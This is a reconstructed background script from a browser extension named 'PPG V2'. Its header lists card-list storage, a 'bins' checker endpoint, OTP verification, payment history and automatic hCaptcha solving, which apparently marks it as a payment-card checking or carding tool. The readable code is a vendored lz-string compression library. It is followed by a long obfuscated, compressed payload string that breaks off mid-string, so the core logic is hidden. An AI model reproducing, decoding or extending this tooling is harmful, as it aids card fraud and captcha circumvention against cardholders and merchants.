// Restored from scripts/background/background.js (PPG V2 extension bundle)
"use strict";

/*
 *
 * MODULE    : Extension service worker - message routing, rules, payments history
 * SOURCE    : recovered from obfuscated bundle (7-pass pipeline + humanize pass)
 * BEHAVIOR  : chrome.tabs.query, chrome.tabs, chrome.tabs.sendMessage, chrome.runtime.lastError, chrome.runtime, chrome.storage.local.get, chrome.storage.local, chrome.storage, chrome.storage.local.remove, chrome.storage.local.set
 * ENDPOINTS : https://v2checker.com | https://v2checker.com/api/bins | https://v2checker.club/service2/api/otp | https://v2checker.club/service2/api/otp/verify | http:// | https://
 * KEY DATA  : INJECT_DATA, cardList, screenshotEnabled, AUTOHIT, HEAD, paymentHistory, email, hcaptcha_auto_open, hcaptcha_auto_solve, hcaptcha_click_delay_time, hcaptcha_solve_delay_time, hcaptcha_reload_delay_time
 *
 * OVERVIEW  : This module is part of the PPG V2 browser extension, recovered from an obfuscated bundle. Reconstructed behaviour: it issues HTTP requests, sends messages to the extension runtime, handles incoming runtime messages, reads and writes extension storage. All identifiers have been renamed from machine-generated names; the original -> readable mapping ships alongside this file (.map.json).
 * DATA      : Key constants/strings observed in this module: LZString, |AP=0*O9HHX7GkJ^1,ZG?>mB/*DnX!lY]1, 4,r/47Cs+n|BHrLscJ!q$*^E]b/:5q%tW#2(;.GE5rH8#H4@]km, WeP}>`,~7Tl, qg{qG3$Q`D^2mNm4[*qdmPz.ugiHn!4s27S{$*G@>H$=[R^{tLk, flHViZF8>x^/O{~^!5d_c?oOdr<~9m)a6U$j{*)T2x^.
 */
var moduleFacade,
  TaInihC,
  decodedStringCache,
  stringList,
  localState,
  textDecoder,
  localStateAlt,
  buffer,
  callArgument,
  callArgumentAlt,
  moduleFacadeAlt,
  objectOutcome,
  computedNumber;
// ── lz-string compression library (vendored copy; canonical names applied) ──
moduleFacade =
  /*
   * SUMMARY: Runs a block of module logic. Returns computed values.
   */
  (function () {
    var fromCharCode = String.fromCharCode,
      encodedPayload = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=",
      uriSafeAlphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+-$",
      optionsRecord = {},
      lzApi;
    /*
     * SUMMARY: Runs a block of module logic. Takes 2 arguments (alphabet, character). Returns computed values.
     */
    function getBaseValue(alphabet, character) {
      if (!optionsRecord[alphabet]) {
        var i;
        optionsRecord[alphabet] = {};
        for (i = 0; i < alphabet.length; i++) optionsRecord[alphabet][alphabet.charAt(i)] = i;
      }
      return optionsRecord[alphabet][character];
    }
    lzApi = {
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      compressToBase64: function (callArgumentFifth) {
        var compressValue;
        if (null == callArgumentFifth) return "";
        /* 6 => base64 bits per character */
        compressValue = lzApi._compress(callArgumentFifth, 6, function (charCode) {
          return encodedPayload.charAt(charCode);
        });
        /* 4 => nibble (half byte) width */
        switch (compressValue.length % 4) {
          default:
          case 0:
            return compressValue;
          case 1:
            return compressValue + "===";
          case 2:
            return compressValue + "==";
          case 3:
            return compressValue + "=";
        }
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      decompressFromBase64: function (callArgumentFifth) {
        /* 32 => crypto digest length (bytes) */
        return null == callArgumentFifth
          ? ""
          : "" == callArgumentFifth
            ? null
            : lzApi._decompress(callArgumentFifth.length, 32, function (index) {
                return getBaseValue(encodedPayload, callArgumentFifth.charAt(index));
              });
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      compressToUTF16: function (callArgumentFifth) {
        /* 15 => numeric constant used in the surrounding arithmetic (return null == callArgumentFifth ? "" : lzApi._compress(callArgumentFifth, 15, function (c) */
        return null == callArgumentFifth
          ? ""
          : lzApi._compress(callArgumentFifth, 15, function (charCode) {
              return fromCharCode(charCode + 32);
            }) + " ";
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      decompressFromUTF16: function (callArgumentFifth) {
        /* 16384 => numeric constant used in the surrounding arithmetic (return null == callArgumentFifth ? "" : "" == callArgumentFifth ? null : lzApi._decompress) */
        return null == callArgumentFifth
          ? ""
          : "" == callArgumentFifth
            ? null
            : lzApi._decompress(callArgumentFifth.length, 0x4000, function (index) {
                return callArgumentFifth.charCodeAt(index) - 32;
              });
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns a result.
       */
      compressToUint8Array: function (callArgumentFifth) {
        for (
          var compressValue = lzApi.compress(callArgumentFifth),
            callArgumentOther = new Uint8Array(2 * compressValue.length),
            i = 0,
            loopCounterNext = compressValue.length;
          i < loopCounterNext;
          i++
        ) {
          var loopCounterVariant = compressValue.charCodeAt(i);
          /* 8 => bits per byte */
          callArgumentOther[2 * i] = loopCounterVariant >>> 8;
          /* 256 => byte value range (2^8) */
          callArgumentOther[2 * i + 1] = loopCounterVariant % 256;
        }
        return callArgumentOther;
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      decompressFromUint8Array: function (callArgumentFifth) {
        var emptyListNext;
        if (null == callArgumentFifth) return lzApi.decompress(callArgumentFifth);
        for (
          var arrayInstance = new Array(callArgumentFifth.length / 2), i = 0, loopCounterNext = arrayInstance.length;
          i < loopCounterNext;
          i++
        )
          arrayInstance[i] = 256 * callArgumentFifth[2 * i] + callArgumentFifth[2 * i + 1];
        emptyListNext = [];
        return (
          arrayInstance.forEach(function (index) {
            emptyListNext.push(fromCharCode(index));
          }),
          lzApi.decompress(emptyListNext.join(""))
        );
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      compressToEncodedURIComponent: function (callArgumentFifth) {
        return null == callArgumentFifth
          ? ""
          : lzApi._compress(callArgumentFifth, 6, function (charCode) {
              return uriSafeAlphabet.charAt(charCode);
            });
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      decompressFromEncodedURIComponent: function (callArgumentFifth) {
        return null == callArgumentFifth
          ? ""
          : "" == callArgumentFifth
            ? null
            : ((callArgumentFifth = callArgumentFifth.replace(/ /g, "+")),
              lzApi._decompress(callArgumentFifth.length, 32, function (index) {
                return getBaseValue(uriSafeAlphabet, callArgumentFifth.charAt(index));
              }));
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      compress: function (callArgumentFifth) {
        /* 16 => hexadecimal representation width */
        return lzApi._compress(callArgumentFifth, 16, function (charCode) {
          return fromCharCode(charCode);
        });
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes 3 arguments (uncompressed, bitsPerChar, getCharFromInt). Returns a result.
       */
      _compress: function (uncompressed, bitsPerChar, getCharFromInt) {
        if (null == uncompressed) return "";
        var loopCounterNext,
          callArgumentFifth,
          i,
          optionsRecordAlt = {},
          optionsRecordNext = {},
          candidateWord = "",
          keywordTagVariant = "",
          keywordTagExtra = "",
          enlargeIn = 2,
          _oAanbjn = 3,
          loopCounterVariant = 2,
          outputData = [],
          bitBuffer = 0,
          bitPosition = 0;
        for (i = 0; i < uncompressed.length; i += 1)
          if (
            ((candidateWord = uncompressed.charAt(i)),
            Object.prototype.hasOwnProperty.call(optionsRecordAlt, candidateWord) ||
              ((optionsRecordAlt[candidateWord] = _oAanbjn++), (optionsRecordNext[candidateWord] = !0)),
            (keywordTagVariant = keywordTagExtra + candidateWord),
            Object.prototype.hasOwnProperty.call(optionsRecordAlt, keywordTagVariant))
          )
            keywordTagExtra = keywordTagVariant;
          else {
            if (Object.prototype.hasOwnProperty.call(optionsRecordNext, keywordTagExtra)) {
              if (keywordTagExtra.charCodeAt(0) < 256) {
                for (loopCounterNext = 0; loopCounterNext < loopCounterVariant; loopCounterNext++) {
                  bitBuffer <<= 1;
                  bitPosition == bitsPerChar - 1
                    ? ((bitPosition = 0), outputData.push(getCharFromInt(bitBuffer)), (bitBuffer = 0))
                    : bitPosition++;
                }
                for (
                  callArgumentFifth = keywordTagExtra.charCodeAt(0), loopCounterNext = 0;
                  loopCounterNext < 8;
                  loopCounterNext++
                ) {
                  bitBuffer = (bitBuffer << 1) | (1 & callArgumentFifth);
                  bitPosition == bitsPerChar - 1
                    ? ((bitPosition = 0), outputData.push(getCharFromInt(bitBuffer)), (bitBuffer = 0))
                    : bitPosition++;
                  callArgumentFifth >>= 1;
                }
              } else {
                for (
                  callArgumentFifth = 1, loopCounterNext = 0;
                  loopCounterNext < loopCounterVariant;
                  loopCounterNext++
                ) {
                  bitBuffer = (bitBuffer << 1) | callArgumentFifth;
                  bitPosition == bitsPerChar - 1
                    ? ((bitPosition = 0), outputData.push(getCharFromInt(bitBuffer)), (bitBuffer = 0))
                    : bitPosition++;
                  callArgumentFifth = 0;
                }
                for (
                  callArgumentFifth = keywordTagExtra.charCodeAt(0), loopCounterNext = 0;
                  loopCounterNext < 16;
                  loopCounterNext++
                ) {
                  bitBuffer = (bitBuffer << 1) | (1 & callArgumentFifth);
                  bitPosition == bitsPerChar - 1
                    ? ((bitPosition = 0), outputData.push(getCharFromInt(bitBuffer)), (bitBuffer = 0))
                    : bitPosition++;
                  callArgumentFifth >>= 1;
                }
              }
              0 == --enlargeIn && ((enlargeIn = Math.pow(2, loopCounterVariant)), loopCounterVariant++);
              delete optionsRecordNext[keywordTagExtra];
            } else
              for (
                callArgumentFifth = optionsRecordAlt[keywordTagExtra], loopCounterNext = 0;
                loopCounterNext < loopCounterVariant;
                loopCounterNext++
              ) {
                bitBuffer = (bitBuffer << 1) | (1 & callArgumentFifth);
                bitPosition == bitsPerChar - 1
                  ? ((bitPosition = 0), outputData.push(getCharFromInt(bitBuffer)), (bitBuffer = 0))
                  : bitPosition++;
                callArgumentFifth >>= 1;
              }
            0 == --enlargeIn && ((enlargeIn = Math.pow(2, loopCounterVariant)), loopCounterVariant++);
            optionsRecordAlt[keywordTagVariant] = _oAanbjn++;
            keywordTagExtra = String(candidateWord);
          }
        if ("" !== keywordTagExtra) {
          if (Object.prototype.hasOwnProperty.call(optionsRecordNext, keywordTagExtra)) {
            if (keywordTagExtra.charCodeAt(0) < 256) {
              for (loopCounterNext = 0; loopCounterNext < loopCounterVariant; loopCounterNext++) {
                bitBuffer <<= 1;
                bitPosition == bitsPerChar - 1
                  ? ((bitPosition = 0), outputData.push(getCharFromInt(bitBuffer)), (bitBuffer = 0))
                  : bitPosition++;
              }
              for (
                callArgumentFifth = keywordTagExtra.charCodeAt(0), loopCounterNext = 0;
                loopCounterNext < 8;
                loopCounterNext++
              ) {
                bitBuffer = (bitBuffer << 1) | (1 & callArgumentFifth);
                bitPosition == bitsPerChar - 1
                  ? ((bitPosition = 0), outputData.push(getCharFromInt(bitBuffer)), (bitBuffer = 0))
                  : bitPosition++;
                callArgumentFifth >>= 1;
              }
            } else {
              for (
                callArgumentFifth = 1, loopCounterNext = 0;
                loopCounterNext < loopCounterVariant;
                loopCounterNext++
              ) {
                bitBuffer = (bitBuffer << 1) | callArgumentFifth;
                bitPosition == bitsPerChar - 1
                  ? ((bitPosition = 0), outputData.push(getCharFromInt(bitBuffer)), (bitBuffer = 0))
                  : bitPosition++;
                callArgumentFifth = 0;
              }
              for (
                callArgumentFifth = keywordTagExtra.charCodeAt(0), loopCounterNext = 0;
                loopCounterNext < 16;
                loopCounterNext++
              ) {
                bitBuffer = (bitBuffer << 1) | (1 & callArgumentFifth);
                bitPosition == bitsPerChar - 1
                  ? ((bitPosition = 0), outputData.push(getCharFromInt(bitBuffer)), (bitBuffer = 0))
                  : bitPosition++;
                callArgumentFifth >>= 1;
              }
            }
            0 == --enlargeIn && ((enlargeIn = Math.pow(2, loopCounterVariant)), loopCounterVariant++);
            delete optionsRecordNext[keywordTagExtra];
          } else
            for (
              callArgumentFifth = optionsRecordAlt[keywordTagExtra], loopCounterNext = 0;
              loopCounterNext < loopCounterVariant;
              loopCounterNext++
            ) {
              bitBuffer = (bitBuffer << 1) | (1 & callArgumentFifth);
              bitPosition == bitsPerChar - 1
                ? ((bitPosition = 0), outputData.push(getCharFromInt(bitBuffer)), (bitBuffer = 0))
                : bitPosition++;
              callArgumentFifth >>= 1;
            }
          0 == --enlargeIn && ((enlargeIn = Math.pow(2, loopCounterVariant)), loopCounterVariant++);
        }
        for (callArgumentFifth = 2, loopCounterNext = 0; loopCounterNext < loopCounterVariant; loopCounterNext++) {
          bitBuffer = (bitBuffer << 1) | (1 & callArgumentFifth);
          bitPosition == bitsPerChar - 1
            ? ((bitPosition = 0), outputData.push(getCharFromInt(bitBuffer)), (bitBuffer = 0))
            : bitPosition++;
          callArgumentFifth >>= 1;
        }
        for (;;) {
          if (((bitBuffer <<= 1), bitPosition == bitsPerChar - 1)) {
            outputData.push(getCharFromInt(bitBuffer));
            break;
          }
          bitPosition++;
        }
        return outputData.join("");
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      decompress: function (callArgumentFifth) {
        /* 32768 => numeric constant used in the surrounding arithmetic (return null == callArgumentFifth ? "" : "" == callArgumentFifth ? null : lzApi._decompress) */
        return null == callArgumentFifth
          ? ""
          : "" == callArgumentFifth
            ? null
            : lzApi._decompress(callArgumentFifth.length, 0x8000, function (index) {
                return callArgumentFifth.charCodeAt(index);
              });
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes 3 arguments (loopCounterNext, resetValue, getNextValue). Returns computed values.
       */
      _decompress: function (loopCounterNext, resetValue, getNextValue) {
        var i,
          w,
          bits,
          mask,
          maxpower,
          power,
          c,
          contextDictionary = [],
          contextEnlargeIn = 4,
          contextDictSize = 4,
          contextNumBits = 3,
          contextEntry = "",
          contextResult = [],
          context = {
            val: getNextValue(0),
            position: resetValue,
            index: 1,
          };
        for (i = 0; i < 3; i += 1) contextDictionary[i] = i;
        for (bits = 0, maxpower = Math.pow(2, 2), power = 1; power != maxpower;) {
          mask = context.val & context.position;
          context.position >>= 1;
          0 == context.position && ((context.position = resetValue), (context.val = getNextValue(context.index++)));
          bits |= (mask > 0 ? 1 : 0) * power;
          power <<= 1;
        }
        switch (bits) {
          case 0:
            for (bits = 0, maxpower = Math.pow(2, 8), power = 1; power != maxpower;) {
              mask = context.val & context.position;
              context.position >>= 1;
              0 == context.position && ((context.position = resetValue), (context.val = getNextValue(context.index++)));
              bits |= (mask > 0 ? 1 : 0) * power;
              power <<= 1;
            }
            c = fromCharCode(bits);
            break;
          case 1:
            for (bits = 0, maxpower = Math.pow(2, 16), power = 1; power != maxpower;) {
              mask = context.val & context.position;
              context.position >>= 1;
              0 == context.position && ((context.position = resetValue), (context.val = getNextValue(context.index++)));
              bits |= (mask > 0 ? 1 : 0) * power;
              power <<= 1;
            }
            c = fromCharCode(bits);
            break;
          case 2:
            return "";
        }
        for (contextDictionary[3] = c, w = c, contextResult.push(c); ;) {
          if (context.index > loopCounterNext) return "";
          for (bits = 0, maxpower = Math.pow(2, contextNumBits), power = 1; power != maxpower;) {
            mask = context.val & context.position;
            context.position >>= 1;
            0 == context.position && ((context.position = resetValue), (context.val = getNextValue(context.index++)));
            bits |= (mask > 0 ? 1 : 0) * power;
            power <<= 1;
          }
          switch ((c = bits)) {
            case 0:
              for (bits = 0, maxpower = Math.pow(2, 8), power = 1; power != maxpower;) {
                mask = context.val & context.position;
                context.position >>= 1;
                0 == context.position &&
                  ((context.position = resetValue), (context.val = getNextValue(context.index++)));
                bits |= (mask > 0 ? 1 : 0) * power;
                power <<= 1;
              }
              {
                contextDictionary[contextDictSize++] = fromCharCode(bits);
                c = contextDictSize - 1;
                contextEnlargeIn--;
              }
              break;
            case 1:
              for (bits = 0, maxpower = Math.pow(2, 16), power = 1; power != maxpower;) {
                mask = context.val & context.position;
                context.position >>= 1;
                0 == context.position &&
                  ((context.position = resetValue), (context.val = getNextValue(context.index++)));
                bits |= (mask > 0 ? 1 : 0) * power;
                power <<= 1;
              }
              {
                contextDictionary[contextDictSize++] = fromCharCode(bits);
                c = contextDictSize - 1;
                contextEnlargeIn--;
              }
              break;
            case 2:
              return contextResult.join("");
          }
          if (
            (0 == contextEnlargeIn && ((contextEnlargeIn = Math.pow(2, contextNumBits)), contextNumBits++),
            contextDictionary[c])
          )
            contextEntry = contextDictionary[c];
          else {
            if (c !== contextDictSize) return null;
            contextEntry = w + w.charAt(0);
          }
          contextResult.push(contextEntry);
          contextDictionary[contextDictSize++] = w + contextEntry.charAt(0);
          w = contextEntry;
          0 == --contextEnlargeIn && ((contextEnlargeIn = Math.pow(2, contextNumBits)), contextNumBits++);
        }
      },
    };
    return lzApi;
  })();
"function" == typeof define && define.amd
  ? define(function () {
      return moduleFacade;
    })
  : "undefined" != typeof module && null != module
    ? (module.exports = moduleFacade)
    : "undefined" != typeof angular &&
      null != angular &&
      angular.module("LZString", []).factory("LZString", function () {
        return moduleFacade;
      });
TaInihC = void 0x0;
(
  /*
   * SUMMARY: Runs a block of module logic. Returns computed values.
   */
  function () {
    var templateText =
        '\u15E1\u6C29\u416C\u0680\u4B30\u5823\u705A\u4220\u2837\u605E,\u01C0\u0800\u1DA0\u0AA0\u1B64\u0258\u0750\u0E09\u2091\xECh\u0248\u7024\u203E\u4046\xD6\x92\u7E20\u2C21\u5A20\u54B4\u6219\u5022\u7823\u5326\u51A0\u01420\u4240\u19F7\u48A0\u32CD\u0B29\u0620\u0279\u2A78\u0311\u4422\u2B95\u5022\u7023\u102D\u3465\u0675\u203A\u4620\u16A0\u0C60\u01E5\u4020\u7B90\u0208\u0112\u5A22\u3726\u4035\u4620\u07F0\u0338\u0218\u0116\u28D03\u4027\u4060\u0507\u7022\u2821\u0620\u3620\u2AAB*\u6B61\u1549\u1313\u4331\u5A20\u6267\u29B8\u0EC0\u09C0\u0251\u0313\u1280\u2220\u5220\u5160\u0A79\u66ED\u7595\u7126\u5330\u7220\u4926\u1820\u036D&\u20E5\u3964\u59F2\u2B31\u20DC\u1AFE\u16E0\u0D40\x80\u3240\u0138\u6876\u3024\u5173\x9D\u1AC0\u0633\u4A5A\u6820\u27C6\u28A5\u3844\u6420\u016C\u02F8\u7873\u0FED\u29A0\u6246\u08AA\u08B1\u7A51\u12A2\u6020\u0E20\u2CC9\u29B3\u3130W\u0141\u6A28+\u3E6E\u5700\u12D9\u3277\u30A0\u34B4\u302A\u0603\u2A20\u1721\u0140\u0194\u2061\u03E6\u1024\u6B20\u0869\u44C9\u7A82-\u69E3\u798C\u1850\u5B66\u7220\u4130\u1922\u1925\u195C\u0AE7\u6B15\u2E21\u432D\u72A4\u5904\u15EC\u4933\u268B\u5AC0\u03DA\u76C5\u2D37\u30F2\u109D\u3530\u0B7Be\u0764\u02A3\u28F4\u3272\u47E8\xC2\u3235\u5BE0\u0438\u72D6\u4323\u6091\u01C6\u2136\u6890\u2B71\u2326\u38D0\u4971\u1066\u21D4\u7CAF\u6432\u3091\u2659\u2DE5\u3832\u6D38\u0DC6\u55A0\u7E51\u1122\u1278\u2228\u0460\u6192\u2222\u23AE\u0BB2\u7D5F\u5B67\u1238\u1820\u2227\u7032\u6A30\u2640\u0D48\u4AD9\u2121\u04E4\u35B1\u2961\u6268\u6F27\u4D00\u28CC\u52A0\u046D\u6390\u184D\u5561\u02D9\u3642\u6AE1\u11E8\u0C96\u29A2\u1449\u3C4C\u29A7\u2C08\u4C67\u051D\u6399\u5A91\u5871\u0A74\u58B0\u05AB\u5C08\u6B73\u0E6A\u1E64\u0C48\u2440\u4027\u3887\u0141\u385E\u48A3\u497C\u23A0\u715F\u0902\u383F\u4D52\u6C81\u2FB2\u3870\u4121\u7C2D\u0C20\u1420\u4901\u083C\u2949\u798F\u0DEA\u5459\u0431\u2C31\u60F3\u494D\u47F2\u016E:\u6C91\u4D7A\u767E\u0B00\u3045\u2828\u2642\u2D51\u1291\u4BB0\u022C\u0DC0\u7E91\u4E03\u3896\u2662\u5D7C\u46E1\u152D\u04E1\u0A31\u0AC1\u702D\u0824\u0252\u07F3\u6B25\u0AB2\u6E22\u0D52\u3259\u0BB3\u5C6C\u4412\u544C\u0A71\u6A48\u09B1\u094C\u2CB0\x8A\u3184\u4C40\u24C9\u2050\u302D\u2890\u18A7\xF6\u1D6D\u0490\u0425\u0890\u1A22\u11B2\u1A29\u49F2\u12C8\u4212\u04A5\u34B5\u3983\u4152\u0E49\u60AA\u1FAF\u4880\u2DE9\u20CC\u1062\u6188\u2866\u218C\u1F62\u11C6\u1B2D\u20E8\u0425\u5840\u0B2C\u0393\u2DE2\u1044\u1A28\u7318\u74EC\u1548\u390D\u6023\u092D\u60CD\u3B4E\u64F0\u2AAA\u4842\u2728\u78E4\u2E61\u01D4\u070D\u297C\u12C0\u08E4\u0448\u19DC\u33A0\u0930\u2864\u60C2\u13BF\u48AC\u5B22h\u2BAA\u48F0\u1622\u20A8\u132A\u29F9\u1FA9\u68B5\u03E6\u6162\u08A9\u15CA\u1FA1\u6910\u272B\u61D8\u1D68\u0441\u1148\u7218\u37AF\u49A5\u352E\u24A9\x8A\u48D6\u20AE\u18A8\u0704\u2457\u046C\u71C6\u1AEE\u193C\u3034\u2090\u296D\u70B0\u4445\u084C\u28EE\u28F0\u2E6D\u2038\u1A2D\u2CF8\u0765\u3441\u0701\u050A\x8E\u29C6\u15A7\u28D6\u2721\u5050\u0A01\u04E4\u0620\u213C\u5F61\u1060\u2DE2\u6172\u374E\u1948\u23BC\u70A2\u29AD\u518E\u38B7\u707E\u0443\u78A8\u0FE8\u41C6\u37A6\u40E0\u0627\u1100\u33AA\u0881\u4764\u21E6\u2D2F\u6174\u3F8B\u4891\u1A27\u6A14\u37A28\u1AE3\u4060\u2665h\u3526h\u3A63\u4AC0\u33AD\u28D1\u162E\u29B7\u1425\u3054\u24CC\u40AAi\u4998\x89\u2158\u23A2U\u2EEC\u03DC\x8A\u3442\u63B1\u08F0\u356E\u25D4\u2D2F\u65EE\u3943\u1304\u2DE9\u60E8\u24CD\u6454\u3569\u2198\u29A0\u045A\u2D29\u6091\u0460\u0DD9\u37AD\u44F0\u2BAE\u2044\u1329\u60E0\u3EAF\u4850\u286A\u21C6\u0E4E\u4891\u02A1\u5D30\u35E4\u543C\u56E6\u2212\u29AA\u2BD8\u0125\u3438\u04AB\u12E8\u0C20\u621E\u1427\u710A\u2E6D\u65B0\u3021&\u3027\u0BEA\u1050\u20B8\u3F20\u60C2\u07A2\u21B0\u37AB\u69A5\u1F64\u0826\u16E4\u216C\u20A5\u0952\u1AE9\u150A\u20A1q\u6869\u4868\u2044\u1A8B\u2461\u493B\u6152\xA0\u68CE\u3850\u18A1\u305E\u4748\u4721\xA2\u46D0\u10B5\u4C76\u0233\u1C36\u6281\u1E22\u4029\u0180\u6AA1\u6828\u4121\u7C20\u1834\u0573\u1050\u5218\u2F91\u4550\xB0\u3709\u1484\u0840\u7EF3\u40CC\u0B81\u184A\u4410\u0423\u102E\u4108\u6C21\u0492\u01A0\u75E8\u10E8\u0580\u0357\u4228\u1823\u1028\u4570\u2B2C\u6CA8\xC0\u4430\u2064\u1340\u53D7`\u0823\u747E\u0178\u4AAA\u70AF\u05A1\u0E63\u3948\u0A43\u7248\u237Cf\u206A\u0668\u0DEC\u4844\u089D\u63F1\u4468Q\u7043\u0A70\u0984\u1528(\u7D2F\u50FB\u4640\u2175\u2174\u0EB2\u684E\u2062\u06A2\u6659\u0550\xEA\u30F3\u08A0\u3E6A\u3C32\u0C62\u545A\u2398e\u2880\u67B1\u112A\u22FC\u0780\u38AC\u4026\u1DB3\u1C26\u0218\u1CA5\u6F80\u02F8\u7666\u2B19\u0128\u27F1\u016A\u1BC1\u6A2C\u01C0\u3032\u1485\u4330\u253A\u70BC\u0D51\u1C35\u61E6\u13A3\u123C\u7410\u24C4\u3C9E\u4C4C\u616B\u60C0\u2460\u1239\u10BB\u4F62\u5232\u52C8\u2F20\u2491\u44E8\u6A28\u1105\u0B00\u3027\u0840\u1121\u6A28\u4132\u1826\u202E\u4528\u312B\u5859\xC0\u38AF\u518C\u0D83\u6120\u62D3\u0423\u6040\u6528\u22A8\u4061\u04CC\u563F\u2130\u47AA\u1038\u0124\u23B3\u2C9E\u0424\u6AA1\u08F7\u0BB0\u0326\xAA\u1F40\u3733\u0AB9\u2222\u5A42\u0410\u6F2B\u3058\u5013\u482B\u31DC\u1940\u27B3\u0270\u34E0\u602E\u4320\u74A1\u109E\u06E1\u4E32\u2945\u1120\u344D\u0214\u12C4\u548B\u46C0\u3EA9\u2864\u0589\u6937\u3192\u0C21\u2257\u12D8\u0701\u087D\u4028\u69A2\u58FC\u01F1\u2622\u1053\u0570\u1236\u1304\u1FA6n\u04B4\u22AA\u28EE8\u2C3A\u4253\u0379\u502B\u0160\u0321\u0880\u0360\u672F\u48B4\u09EB\u0F38\xD1\u17A0\u1828\u017A\u3BA2\u1231\u0275\u64A7\u70DB\u0FC5\u7022\u10D6\u0233\u2657\u01E8\u2BA7\u6884\u0498\u3F21\u04D7\u0C34\u1D35\u21C8\u1562\u683A\u6358\u2F20\u4026\u0410\u5E2E\u2831\u0111\u57A7\u79F1\u5C55\u1857\u4290\u364F\u6488\u3140\u2D60\u6084`\u5B27\u70F6\u17A2\u2560\u31E8\u15C7\u6F45\u2195\u0223\u4055\u6DA8\u61F8\u41C6\u1330\u0F33\u6100\u5B26\u4C9D0\u442B\u383A\u09E0\u6C2D\xDC\u1DD6\u723C\u4382\u10F5\u5738\u0280\u086A\u0888\u0DC0\u033B\u4060\u03DB\u385E\u432A\u1465\u52A8\u0378\u3127\u4105\u0D78\u4537\u4464\u0802\u1B95\u33C4\u0425\u1856\u05D0\u3AAD\u6431\u0A31\u2A31\u611C\u1930\u7E4D\u02FC\u1173\u0822\u0768\u604C\u406F\u107C\u1BAE\u7040\u0673\u3440\u4344\u23E5\u1867\u4068\u2B2E\u0AFA\u0C24\u643B\u61A0\u1922\u7CC0\u42C4\u1AE1\u1070\u41A0\u06B0\u2E4C1\u056F\u5196\x81\u154D\u4259\u20A1\u6042\u77AD\u112D\u382A\u0B00\u5632\u69CA\u0621\u483C\u4160\u1061\u3889\u4B78\u38AA\u3071\u0531\u2526\xA2\u08A1\u6A34\u2130\u0764\u3985\u6248\u45F0\u0830\u4DE8\u7827\u706B\u4C23\u5BCE\u23D2\u2949\u6031\xA4\u1DAA\u08BC\u0FC1\u12D1W\u0971\u2C20\u23B6\u1F66\u0A4E\u2548\u74AD\u3647\u5D60\u2B36\u70B8\u1063\u7231\u2130\u2C0F\u125C\u6980\u677B\u60FA\u08A0\u6C23T\u016C\u4043\u4AFC\u6AA0\u102D\u0655\u2C61\u5C2E\u1674\u103C\u31FE\u1DB3\u283A\u6240\u3636\u0A51\u0498\u2626\xC6\u078C\u2037\u11A5\u11E2\u724D\u0240\u06C9\u309B\u56C8\u50A1\u4043\u2AC1\u4938\u297C\u0A8B\u3844\u53D8\u0700\u7461\u6A80\u2EAE\u1913\u67C1\u34B1\u6057\u1045\u533E\xA0\u0FE6\u562C\xA0\u0DEA\u3165\u07F1\u263D\u61B0\u0801\u0A31\u111C\u0BE8\u2464\u02F8\u312E\u65E7\u0D60\u5BDA\u70F8\u0B20\u585E\u4133\u2226\u2428\u0600\u08A1\u5D0C\u4DC1\u55A2\u7AE4\u3BB3\u12AA\u63AC\u33A5\u5C9C\u4490\u392E\u184B\u0BE0\u1A32\u50B5\u0241\u2D3C\u4370\u2220\u4060\u3152\u19D6\u206C\u0E51\u7937\u0286\u6042\u5C40\u1404\u2566\u787B\u41AA\u52AC\u1478\u4BD1\u0823\xC2\u1DB3\u1057\u1240\u33A4\u5B53\u2C60\u2806\u1064\u4DE9\u4033\u10A2\u0E60\u3A40\u1392\u2EE3\u4864\u0570\u45F2\u107B\u08A1\u652F\u5022\u0AF2\u104B\u19F4\u3520\u242D\u6240\u47A1\u10EB\u49E1\u7C30\u4FF9\u1941\u24EE\xA1\u3026\u7225\u0380\u2B3D\u6458\u5460\u339A\u51D8\u1B03\u4A57\u124C\u6220\u0422\u0704\u69A1\u5C98\u0D00\u0927\u703C\u4B32\u060A\u61E8\u23B1\u609C\u40F0\xE0\u48F5\xE1\u7109\u4051\u7941\u0830\u22D5\u5ADB\u3664\u01A0\u082A\u0903\u05A8\u7D3B\u485F\u0320\u2133\u60B0\u3E78\u6067\u1283\u2574\u0831\u0841\u73FA\u32C2\u033D\u2020\u62B8\u2B8B\u308B\u45C0\u28A6\u111A\u08A0\u7822\u1192\u1821\u7030\u22F8\u3E67\u1464\xB0\u406B\u20B1\u12E1\xA0\u41E6\u0323\u3841\u1BB2\u12C1\u623B\u1A40\u69AD\u2058\xE0\u0431\xB5\u0391\u4058\u617A\u06A5\u0477\u0570\u3AA4\u086C\u5FE1\u2635\u20A9\u1563\u2A3A\u032A\u2222\u3084\u44C8\u3F2F\u50D6\u05A0\u01BF\u10E0\xE3\u3450\u036C\u0125\u244C\u04C8\u0FBA\u30C1\u0801\u0E7B\u2040\u1FAC\u0234\u017A\u1DF0\u246A\u0436\u1351\u08A8\u0840\u0337\u0454\u122D\u4E5E\u40D0\u2C75\u4DB0\u0386\u7344\u60D7\u0CD8\u7E3B\u69A5\u0DBC\u084E\u61CC\u0E40\u749E\u0374\u1648\u046C\u0334\u50AA\x8B\u054C\u1922\u4A27\u4F03\u10E0\u2468\u063C\u50D7\u04A9\u0823:\u2916\u15D0\u2282\u4C2D\xA8\u0800\u2863\u0524\u6495\u0690\u06A2\u1CAB\x9D\u0570\u3943\u1236\u4061\u52D4\u3CD2\u5C32\u5044\u06B8\u0D3A\u51A3\u383A\u0229\u